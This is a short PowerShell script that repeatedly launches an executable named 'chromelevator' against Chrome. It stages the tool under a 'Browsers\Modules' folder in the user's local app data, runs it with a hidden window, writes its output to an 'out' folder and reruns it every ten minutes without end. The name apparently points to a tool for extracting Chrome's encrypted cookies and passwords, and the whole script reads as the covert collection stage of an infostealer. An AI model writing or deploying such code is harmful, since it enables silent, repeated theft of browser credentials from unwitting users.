$global:TargetDirectory = Join-Path $env:LOCALAPPDATA "Browsers"
$global:ModuleDirectory = Join-Path $global:TargetDirectory "Modules"
$global:ModuleCBI = Join-Path $global:ModuleDirectory "cbi"
$global:mcbi_x64 = Join-Path $global:ModuleCBI "chromelevator_x64.exe"
$global:mcbi_arm64 = Join-Path $global:ModuleCBI "chromelevator_arm64.exe"

$Architecture = $env:PROCESSOR_ARCHITEW6432

if ([string]::IsNullOrWhiteSpace($Architecture)) {
    $Architecture = $env:PROCESSOR_ARCHITECTURE
}

switch ($Architecture.ToUpper()) {
    { $_ -in @("ARM64") } {
        $global:mcbi = $global:mcbi_arm64
        break
    }
    { $_ -in @("AMD64", "X64") } {
        $global:mcbi = $global:mcbi_x64
        break
    }
    default {
        throw "Unsupported architecture: $Architecture"
    }
}

# Validate executable
if (!(Test-Path -LiteralPath $global:mcbi -PathType Leaf)) {
    throw "Executable not found: $global:mcbi"
}

# Create output directory
$outDir = Join-Path (Get-Location) "../../out/"
New-Item -ItemType Directory -Path $outDir -Force | Out-Null

# Run continuously
while ($true) {
    try {
        $process = Start-Process -FilePath $global:mcbi `
            -ArgumentList @("-f", "chrome", "-o", "../../out/") `
            -WorkingDirectory (Get-Location).Path `
            -WindowStyle Hidden `
            -PassThru

        # Wait until process exits
        $process.WaitForExit()

    }
    catch {
        Write-Warning "Failed to start process: $_"
    }

    Start-Sleep -Seconds 600
}